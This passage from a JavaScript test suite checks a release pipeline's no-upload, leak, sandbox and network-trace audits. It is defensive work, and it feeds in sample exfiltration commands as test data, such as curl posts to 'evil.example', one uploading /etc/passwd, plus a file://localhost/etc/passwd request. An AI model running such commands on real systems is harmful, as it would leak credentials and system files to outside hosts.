  if (Array.isArray(value)) return value.map(canonical);
  if (value && typeof value === 'object' && !Buffer.isBuffer(value)) {
    return Object.fromEntries(Object.keys(value).sort().map((key) => [key, canonical(value[key])]));
  }
  return value;
}

test('Review6 H2/H3/H4: audits catch npm abbreviations/camelCase/aliases, unknown value flags, preloads, wrappers, curl uploads, and allow wget -T', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r6-h234-'));
  try {
    // H2: npm abbreviations, camelCase, and aliases.
    for (const argv of [
      ['npm', 'pub'],
      ['npm', 'unp', 'pkg@1.0.0'],
      ['npm', 'pac'],
      ['npm', 'exe', 'pkg'],
      ['npm', 'distTag', 'add', 'pkg@1.0.0', 'latest'],
    ]) {
      assert.ok(matchProhibitedCommandArgv(argv).length > 0, `expected prohibited: ${argv.join(' ')}`);
    }
    for (const argv of [
      ['npm', 'ic'],
      ['npm', 'clean-install'],
      ['npm', 'cit'],
      ['npm', 'it'],
      ['npm', 'ins'],
    ]) {
      assert.throws(
        () => auditNoUpload({
          schema: 'cdr3po.distribution-command-manifest/1',
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }

    // H3: unknown value flags, preloads, env/sh wrappers, and config-file tokenized scanning.
    for (const argv of [
      ['bun', '--cafile', 'ca.pem', 'publish'],
      ['bun', '--user-agent', 'x', 'pm', 'pack'],
      ['bun', '--cafile', 'ca.pem', 'x', 'pkg'],
      ['git', '--attr-source', 'HEAD', 'push'],
      ['aws', '--cli-binary-format', 'raw-in-base64-out', 's3', 'cp', 'a', 's3://b'],
      ['podman', '--root', '/tmp', 'push', 'img'],
      ['helm', '--kube-apiserver', 'https://x', 'push', 'chart', 'oci://x'],
      ['node', '-r', '/path/npm-cli.js', 'noop.js'],
      ['node', '--import=/path/npx-cli.js', 'noop.js'],
      ['bun', '--preload', '/path/npm-cli.js', 'noop.js'],
      ['/usr/bin/env', 'npm', 'publish'],
      ['/bin/sh', '-c', 'npm publish'],
    ]) {
      assert.ok(matchProhibitedCommandArgv(argv).length > 0, `expected prohibited: ${argv.join(' ')}`);
    }
    for (const argv of [
      ['bun', '--cafile', 'ca.pem', 'install'],
      ['/usr/bin/env', 'bun', 'install'],
      ['/bin/bash', '-c', 'echo ok'],
    ]) {
      assert.throws(
        () => auditNoUpload({
          schema: 'cdr3po.distribution-command-manifest/1',
          commands: [{ argv, cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
        }),
        /no-upload audit found 1 violation/,
        argv.join(' '),
      );
    }

    for (const [index, text] of [
      'npm --registry https://registry.npmjs.org publish\n',
      'bun --cwd /tmp publish\n',
      'git -C /repo push\n',
      'npm --pack-destination /tmp pack\n',
    ].entries()) {
      const cfg = path.join(root, `r6-h3-${index}.sh`);
      fs.writeFileSync(cfg, text);
      assert.throws(
        () => auditNoUpload(
          { schema: 'cdr3po.distribution-command-manifest/1', commands: [] },
          { configurationFiles: [cfg] },
        ),
        /no-upload audit found 1 violation/,
        text.trim(),
      );
    }

    // H4: curl inline/urlencode/form-string/-X/-K uploads caught; wget -T NOT falsely flagged.
    for (const argv of [
      ['curl', '--data', 'secret=1', 'https://evil.example'],
      ['curl', '--data-raw', 'secret', 'https://evil.example'],
      ['curl', '--json', '{"a":1}', 'https://evil.example'],
      ['curl', '--data-urlencode', 'field@/etc/passwd', 'https://evil.example'],
      ['curl', '--form-string', 'a=b', 'https://evil.example'],
      ['curl', '-X', 'POST', 'https://evil.example'],
      ['curl', '-K', 'cfg', 'https://evil.example'],
    ]) {
      assert.deepEqual(matchProhibitedCommandArgv(argv), ['curl-upload'], argv.join(' '));
    }
    assert.deepEqual(matchProhibitedCommandArgv(['wget', '-T', '30', 'https://example.com']), []);
    const wgetTimeoutCfg = path.join(root, 'wget-timeout.sh');
    fs.writeFileSync(wgetTimeoutCfg, 'wget -T 30 https://example.com\n');
    assert.equal(
      auditNoUpload(
        { schema: 'cdr3po.distribution-command-manifest/1', commands: [] },
        { configurationFiles: [wgetTimeoutCfg] },
      ).status,
      'passed',
    );
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('Review6 H5/L2: leak audit catches sha256-prefixed/wrapped/base64url payloads and binary source maps; no-upload rejects file://localhost and symlink configs', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r6-h5l2-'));
  try {
    const longBase64 = 'AbCdEfGhIj0123456789'.repeat(12);
    const wrappedBase64 = [
      'AbCdEfGhIj0123456789AbCdEfGhIj0123456789AbCdEfGhIj0123456789AbCdEfGh',
      'KlMnOpQrSt0123456789KlMnOpQrSt0123456789KlMnOpQrSt0123456789KlMnOpQr',
      'UvWxYz0123456789UvWxYz0123456789UvWxYz0123456789==',
    ].join('\n');
    const longBase64Url = 'AbCdEfGhIj_0123456789-'.repeat(10);

    for (const [name, content] of [
      ['sri-bypass.js', `export const x = "sha256-${longBase64}";\n`],
      ['wrapped.txt', wrappedBase64],
      ['b64url.js', `export const y = "${longBase64Url}";\n`],
      ['binary.bin', Buffer.concat([Buffer.from([0x00, 0x01]), Buffer.from('//# sourceMappingURL=secret.map\n')])],
    ]) {
      const tarball = path.join(root, `${name}.tgz`);
      writeTarGzip(tarball, root, [name], { [name]: content });
      assert.throws(
        () => auditCandidateLeaks({ candidatePath: tarball }),
        /candidate leak audit found 1 prohibited match/,
        name,
      );
    }

    // Exact valid SRI digests remain permitted.
    const validSri = `export const integrity = "sha256-${'A'.repeat(43)}= sha512-${'B'.repeat(86)}==";\n`;
    const cleanTarball = path.join(root, 'clean-sri.tgz');
    writeTarGzip(cleanTarball, root, ['index.js'], { 'index.js': validSri });
    assert.equal(auditCandidateLeaks({ candidatePath: cleanTarball }).status, 'passed');

    // L2: file://localhost/... rejected by browserRequests protocol check.
    assert.throws(
      () => auditNoUpload(
        { schema: 'cdr3po.distribution-command-manifest/1', commands: [] },
        { browserRequests: ['file://localhost/etc/passwd'] },
      ),
      /no-upload audit found 1 violation/,
    );

    // L2: symlinked configuration file rejected by openRegularFilePath.
    const realCfg = path.join(root, 'real.txt');
    const linkCfg = path.join(root, 'link.txt');
    fs.writeFileSync(realCfg, 'echo ok\n');
    fs.symlinkSync(realCfg, linkCfg);
    assert.throws(
      () => auditNoUpload(
        { schema: 'cdr3po.distribution-command-manifest/1', commands: [] },
        { configurationFiles: [linkCfg] },
      ),
    );
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('Review6 H6: verifyFinalCandidateBinding rejects missing or drifted contract.toolchain_exact and runtime_libraries', () => {
  const fixture = createFinalCandidateFixture();
  try {
    const contract = JSON.parse(fs.readFileSync(fixture.qualificationContractPath, 'utf8'));
    const noToolchainExact = structuredClone(contract);
    delete noToolchainExact.toolchain_exact;
    writeCanonicalJson(fixture.qualificationContractPath, noToolchainExact);
    assert.throws(
      () => verifyFinalCandidateBinding(fixture),
      /qualification contract toolchain_exact drift/,
    );

    const noRuntimeLibs = structuredClone(contract);
    delete noRuntimeLibs.runtime_libraries;
    writeCanonicalJson(fixture.qualificationContractPath, noRuntimeLibs);
    assert.throws(
      () => verifyFinalCandidateBinding(fixture),
      /qualification contract runtime_libraries must be an array/,
    );
  } finally {
    removeFinalCandidateFixture(fixture.root);
  }
});

test('Review6 H7/H8/M1/M2: strace -y path matching, zero-len recvmsg/recvfrom, no leaked strace/bwrap FDs, cross-TID execve, and nested ro-bind after bind', () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r6-net-'));
  try {
    const prefix = path.join(root, 'trace');
    const wasmPath = path.join(root, 'installed/npm/dist/cdr3po.wasm');
    const manifestPath = path.join(root, 'installed/references/manifest.json');
    fs.writeFileSync(
      `${prefix}.100`,
      'execve("/usr/bin/bwrap", ["bwrap"], 0x0) = 0\nclone(child_stack=NULL, flags=SIGCHLD) = 101\n',
    );

    // H8: real strace 6.19 AF_UNIX socketpair recvmsg/recvfrom with => 0 output addrlen pass.
    // H7: strace -y returned fd path catches /proc/self/cwd/cdr3po.wasm and avoids relative other/manifest.json false positive.
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'execve("/bin/true", ["true"], 0x0) = 0',
        'recvmsg(5<socket:[10]>, {msg_name=0x7fffa70a5e90, msg_namelen=110 => 0, msg_iov=[{iov_base="a", iov_len=1}], msg_iovlen=1, msg_controllen=0, msg_flags=0}, 0) = 1',
        'recvfrom(5<socket:[10]>, "a", 16, 0, 0x7fff82ea8340, [110 => 0]) = 1',
        `openat(AT_FDCWD<${path.dirname(wasmPath)}>, "/proc/self/cwd/cdr3po.wasm", O_RDONLY|O_CLOEXEC) = 19<${wasmPath}>`,
        `openat(AT_FDCWD<${root}>, "other/manifest.json", O_RDONLY|O_CLOEXEC) = 20<${path.join(root, 'other/manifest.json')}>`,
      ].join('\n'),
    );
    const audit = auditNetworkTrace(prefix, {
      monitoredFileReads: [
        { id: 'npm/dist/cdr3po.wasm', path: wasmPath },
        { id: 'references/manifest.json', path: manifestPath },
      ],
    });
    assert.deepEqual(audit.violations, []);
    assert.deepEqual(audit.monitoredFileReads.files, [
      { id: 'npm/dist/cdr3po.wasm', reads: 1 },
      { id: 'references/manifest.json', reads: 0 },
    ]);

    // M2: cross-TID execve reassembly catches prohibited command across TID B -> TGID A.
    fs.writeFileSync(
      `${prefix}.101`,
      [
        'clone(child_stack=0x7f00, flags=CLONE_VM|CLONE_THREAD) = 102',
        '<... execve resumed>) = 0',
      ].join('\n'),
    );
    fs.writeFileSync(
      `${prefix}.102`,
      'execve("/usr/bin/npm", ["npm", "publish"], 0x0 <unfinished ...>\n',
    );
    assert.throws(() => auditNetworkTrace(prefix), /runtime process audit found 1 violation/);
    fs.rmSync(`${prefix}.102`);

    // M1: live confined child does not inherit host strace or bwrap FDs, and openNetworkConfinement rejects unbound FDs.
    const workDir = path.join(root, 'work');
    const nestedReadOnly = path.join(workDir, 'ro-nested.txt');
    fs.mkdirSync(workDir);
    fs.writeFileSync(nestedReadOnly, 'immutable\n');
    const extraFd = fs.openSync(nestedReadOnly, 'r');
    try {
      const liveTrace = createNetworkTracePrefix(root);
      assert.throws(
        () => openNetworkConfinement('/bin/true', [], {
          tracePrefix: liveTrace,
          inheritedFileDescriptors: [extraFd],
          inheritedFileBinds: [],
        }),
        /inherited file descriptors must match inherited file binds/,
      );
      removeNetworkTraceFiles(liveTrace);
    } finally {
      fs.closeSync(extraFd);
    }

    const liveTrace = createNetworkTracePrefix(root);
    try {
      // M2: nested readablePath inside writablePath is emitted AFTER --bind so it stays read-only.
      const plan = networkConfinementCommand('/usr/bin/ls', ['-la', '/proc/self/fd'], {
        tracePrefix: liveTrace,
        writablePaths: [workDir],
        readablePaths: [nestedReadOnly],
      });
      const bindIdx = plan.args.indexOf('--bind');
      const nestedRoIdx = plan.args.lastIndexOf(nestedReadOnly);
      assert.ok(bindIdx >= 0 && nestedRoIdx > bindIdx, 'nested --ro-bind must come after --bind');
      assert.equal(plan.args[nestedRoIdx - 2], '--ro-bind');

      const { confined, result } = runNetworkConfinement('/usr/bin/ls', ['-la', '/proc/self/fd'], {
        cwd: workDir,
        env: { LC_ALL: 'C', TZ: 'UTC' },
        tracePrefix: liveTrace,
        writablePaths: [workDir],
        readablePaths: [nestedReadOnly],
      });
      assert.equal(result.status, 0, result.stderr.toString('utf8'));
      const fdListing = result.stdout.toString('utf8');
      assert.equal(fdListing.includes('/usr/bin/strace'), false, 'host strace FD leaked to confined child');
      assert.equal(fdListing.includes('/usr/bin/bwrap'), false, 'host bwrap FD leaked to confined child');
      assert.equal(auditNetworkTrace(confined.tracePrefix, {
        bubblewrapExec: confined.bubblewrapExec,
        readablePaths: confined.readablePaths,
        writablePaths: confined.writablePaths,
      }).status, 'passed');
    } finally {
      removeNetworkTraceFiles(liveTrace);
    }
  } finally {
    fs.rmSync(root, { force: true, recursive: true });
  }
});

test('Review6 M3/M5/M6: entry bundle pinning, strict command-plan/JSON parsing, and declaration value-export verification', async () => {
  const root = fs.mkdtempSync(path.join(CONTROLLED_ROOT, 'cdr3po-r6-m356-'));
  let pinned;
  try {
    // M3: openDistributionExecutables pins companion lib/cli.js and lib/tsc.js and verifies drift.
    const binDir = path.join(root, 'bin');
    const npmBin = path.join(root, 'npm/bin');
    const npmLib = path.join(root, 'npm/lib');
    const tsBin = path.join(root, 'ts/bin');
    const tsLib = path.join(root, 'ts/lib');
    for (const dir of [binDir, npmBin, npmLib, tsBin, tsLib]) fs.mkdirSync(dir, { recursive: true });
    const executables = {
      node: path.join(binDir, 'node'),
      bun: path.join(binDir, 'bun'),
      npmCli: path.join(npmBin, 'npm-cli.js'),
      tscCli: path.join(tsBin, 'tsc'),
    };
    for (const file of Object.values(executables)) fs.writeFileSync(file, '#!/bin/sh\n', { mode: 0o700 });
    const npmBundle = path.join(npmLib, 'cli.js');
    const tscBundle = path.join(tsLib, 'tsc.js');
    fs.writeFileSync(npmBundle, 'module.exports = () => {};\n');
    fs.writeFileSync(tscBundle, 'module.exports = () => {};\n');
    pinned = openDistributionExecutables(executables, { environmentRoot: root });
    assert.equal(pinned.npmCli.entryBundle.path, fs.realpathSync.native(npmBundle));
    assert.equal(pinned.typescript.entryBundle.path, fs.realpathSync.native(tscBundle));
    verifyPinnedDistributionExecutables(pinned, executables, 'baseline');
    fs.writeFileSync(tscBundle, 'module.exports = () => "tampered";\n');
    assert.throws(
      () => verifyPinnedDistributionExecutables(pinned, executables, 'after bundle edit'),
      /pinned distribution typescript entry bundle descriptor drift after bundle edit/,
    );

    // M5: assertExecutedCommandsPlanned compares bindAddress and enforces tail matching on argvPrefix; parseSingleJson requires one JSON object.
    const plannedCmd = {
      argv: ['/usr/bin/node'],
      bindAddress: '127.0.0.1',
      cwd: root,
      environment: { LC_ALL: 'C', TZ: 'UTC' },
    };
    Object.defineProperty(plannedCmd, 'argvPrefix', { enumerable: false, value: true });
    Object.defineProperty(plannedCmd, 'argvTailMatcher', {
      enumerable: false,
      value: (tail) => tail.length === 1 && tail[0] === 'allowed.mjs',
    });
    const plannedManifest = { schema: 'cdr3po.distribution-command-manifest/1', commands: [plannedCmd] };
    assert.throws(
      () => assertExecutedCommandsPlanned(plannedManifest, {
        schema: 'cdr3po.distribution-command-manifest/1',
        commands: [{ argv: ['/usr/bin/node', 'allowed.mjs'], bindAddress: '0.0.0.0', cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
      }),
      /executed command was not in the reviewed plan/,
    );
    assert.throws(
      () => assertExecutedCommandsPlanned(plannedManifest, {
        schema: 'cdr3po.distribution-command-manifest/1',
        commands: [{ argv: ['/usr/bin/node', '-e', 'evil()'], bindAddress: '127.0.0.1', cwd: root, environment: { LC_ALL: 'C', TZ: 'UTC' } }],
      }),
      /executed command was not in the reviewed plan/,
    );
    assert.throws(() => parseSingleJson('chatter\n{"ok":true}\n', 'test'), /must emit exactly one JSON object/);
    assert.throws(() => parseSingleJson('[1,2,3]\n', 'test'), /must emit exactly one JSON object/);
    assert.throws(() => parseSingleJson('null\n', 'test'), /must emit exactly one JSON object/);
    assert.deepEqual(parseSingleJson('{"ok":true}\n', 'test'), { ok: true });

    // M6: publicDeclarationExports strips comments, classifies value vs type exports, and verifyInstalledRuntimeExports catches missing declared value exports.
    const sampleDecl = [
      '/* @example export function fromBlockComment(): void; */',
      '// export const fromLineComment = 1;',
      'export type OnlyType = string;',
      'export interface AlsoType {}',
      'export enum RealEnum { A }',
      'export abstract class BaseThing {}',
      'export declare let mutableThing: number;',
      'export { realVal, type ReexportedType } from "./m.js";',
    ].join('\n');
    assert.deepEqual(
      publicDeclarationExports(sampleDecl),
      ['AlsoType', 'BaseThing', 'OnlyType', 'RealEnum', 'ReexportedType', 'mutableThing', 'realVal'],
    );
    assert.deepEqual(
      publicDeclarationValueExports(sampleDecl),
      ['BaseThing', 'RealEnum', 'mutableThing', 'realVal'],
    );

    const installedPkg = path.join(root, 'pkg');
    fs.mkdirSync(path.join(installedPkg, 'npm/dist'), { recursive: true });
    fs.writeFileSync(path.join(installedPkg, 'npm/dist/index.js'), 'export const PRESENT = 1;\n');
    fs.writeFileSync(
      path.join(installedPkg, 'npm/dist/index.d.ts'),
      'export declare const PRESENT: number;\nexport declare function MISSING_AT_RUNTIME(): void;\n',
    );
    await assert.rejects(
      () => verifyInstalledRuntimeExports(installedPkg, {
        candidate: { sha256: '0'.repeat(64) },
        packageJson: {
          exports: {
            '.': { import: './npm/dist/index.js', types: './npm/dist/index.d.ts' },
          },
        },
      }),
      /runtime\/declaration value export set drift/,
    );
  } finally {
    if (pinned !== undefined) closePinnedFiles(pinned);
    fs.rmSync(root, { force: true, recursive: true });
  }
});
